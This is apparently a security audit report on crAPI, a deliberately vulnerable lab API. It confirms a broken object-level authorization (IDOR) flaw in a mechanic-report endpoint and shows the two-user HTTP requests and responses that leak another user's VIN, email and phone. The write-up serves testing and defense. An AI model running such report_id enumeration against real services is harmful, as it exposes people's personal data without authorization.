# H1 Audit — BOLA on GET /workshop/api/mechanic/mechanic_report

**Hypothesis:** GET `/workshop/api/mechanic/mechanic_report` accepts a `report_id` and returns service-report data without verifying the report belongs to the requesting user's vehicle; any authenticated user can read another user's mechanic reports (BOLA/IDOR).

**Auditor method:** Independent two-user reproduction (no verifier evidence consulted).

**Target:** `http://localhost:8888` (crAPI)

---

## Setup (independent)

1. Registered two fresh users via `POST /identity/api/auth/signup`:
   - User A: `audita1785707959@example.com`
   - User B: `auditb1785707959@example.com`
2. Retrieved VIN/pincode from MailHog welcome emails (`http://localhost:8025`).
3. Bound vehicles with `POST /identity/api/v2/vehicle/add_vehicle`:
   - A: VIN `RJ1B79SWG97BR0386`, pincode `1528`
   - B: VIN `4T7NX1728UDH5C718`, pincode `3789`
4. As A, created a mechanic service request via `POST /workshop/api/merchant/contact_mechanic` with unique marker in `problem_details`:
   - Marker: `AUDIT_MARKER_OWNER_A_BOLA_TEST_xyz789`
   - Response: `report_id=7` (`response_from_mechanic_api.id`)

## Success criterion

User B, authenticated only with B's JWT, requests `GET /workshop/api/mechanic/mechanic_report?report_id=7` (A's report) and receives HTTP 200 containing A's VIN and the unique problem marker (or owner PII for A). That would not be allowed under correct object-level authorization.

---

## Observations

### Baseline — owner A reads report 7

```http
GET /workshop/api/mechanic/mechanic_report?report_id=7
Authorization: Bearer <TOKEN_A>
```

**Result:** HTTP 200

```json
{
  "id": 7,
  "mechanic": {"id": 1, "mechanic_code": "TRAC_JHN", "user": {"email": "jhon@example.com", "number": ""}},
  "vehicle": {
    "id": 6,
    "vin": "RJ1B79SWG97BR0386",
    "owner": {"email": "audita1785707959@example.com", "number": "5551007959"}
  },
  "problem_details": "AUDIT_MARKER_OWNER_A_BOLA_TEST_xyz789",
  "status": "pending",
  "created_on": "02 August, 2026, 21:59:59",
  "updated_on": null,
  "comments": []
}
```

### BOLA test — attacker B reads A's report 7

```http
GET /workshop/api/mechanic/mechanic_report?report_id=7
Authorization: Bearer <TOKEN_B>
```

**Result:** HTTP 200 — **same full report body**, including:

- `problem_details`: `AUDIT_MARKER_OWNER_A_BOLA_TEST_xyz789` (A's marker)
- `vehicle.vin`: `RJ1B79SWG97BR0386` (A's vehicle)
- `vehicle.owner.email`: `audita1785707959@example.com`
- `vehicle.owner.number`: `5551007959`

Unauthenticated request correctly returns `401` (`JWT Token required!`), so auth is required but **object ownership is not checked**.

### Cross-check — A reads B's report 8

B created report `id=8` with marker `AUDIT_MARKER_OWNER_B_report` and VIN `4T7NX1728UDH5C718`. A then requested:

```http
GET /workshop/api/mechanic/mechanic_report?report_id=8
Authorization: Bearer <TOKEN_A>
```

**Result:** HTTP 200 with B's VIN, email, phone, and problem marker — bidirectional IDOR.

---

## Source corroboration (cold read of handler only)

`targets/crapi/services/workshop/crapi/mechanic/views.py` — `GetReportView.get`:

- Requires JWT (`@jwt_auth_required`).
- Loads `ServiceRequest.objects.filter(id=report_id).first()`.
- Serializes and returns with **no** comparison of `user` to vehicle owner or assigned mechanic.

This matches the live behavior.

---

## Verdict

**audited-confirmed** — Independently reproduced BOLA/IDOR: any authenticated user can read any mechanic service report by guessing/enumerating `report_id`, receiving another user's VIN, contact details, and problem description.
